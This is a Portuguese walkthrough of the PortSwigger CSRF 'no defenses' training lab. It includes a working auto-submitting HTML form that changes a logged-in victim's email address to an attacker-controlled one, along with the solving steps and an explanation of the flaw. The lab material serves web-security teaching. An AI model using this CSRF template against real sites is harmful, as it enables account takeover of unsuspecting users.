# Lab 01 — CSRF Vulnerability with No Defenses

**Nível:** Apprentice
**URL:** https://portswigger.net/web-security/csrf/lab-no-defenses
**Categoria:** CSRF

## Objetivo

Criar exploit que altere o endereço de e-mail da vítima. Credenciais de teste: `wiener:peter`.

## Vulnerabilidade

A aplicação aceita POST para `/my-account/change-email` com apenas o parâmetro `email`. Não há tokens CSRF, validação de Referer nem restrições SameSite. Qualquer formulário externo pode disparar a ação.

## Passos para resolver

1. Fazer login com `wiener:peter` e capturar a requisição de mudança de e-mail no Burp
2. Confirmar ausência de token CSRF no corpo da requisição
3. Substituir `SEU-LAB-ID` pelo ID do seu lab no exploit abaixo
4. Hospedar no exploit server → "Store" → "Deliver exploit to victim"

## Exploit / Payload

```html
<!-- Hospedar no exploit server e entregar à vítima -->
<html>
  <body>
    <form method="POST" 
          action="https://SEU-LAB-ID.web-security-academy.net/my-account/change-email">
      <input type="hidden" name="email" value="pwned@attacker.com">
    </form>
    <script>
      document.forms[0].submit();
    </script>
  </body>
</html>
```

## Por que funciona

A aplicação não implementa nenhum mecanismo de defesa contra CSRF. O navegador da vítima já possui o cookie de sessão ativo e o inclui automaticamente em qualquer requisição POST direcionada ao domínio alvo. Como não há token imprevisível para validar, o servidor processa a requisição como legítima, alterando o e-mail sem que a vítima perceba.
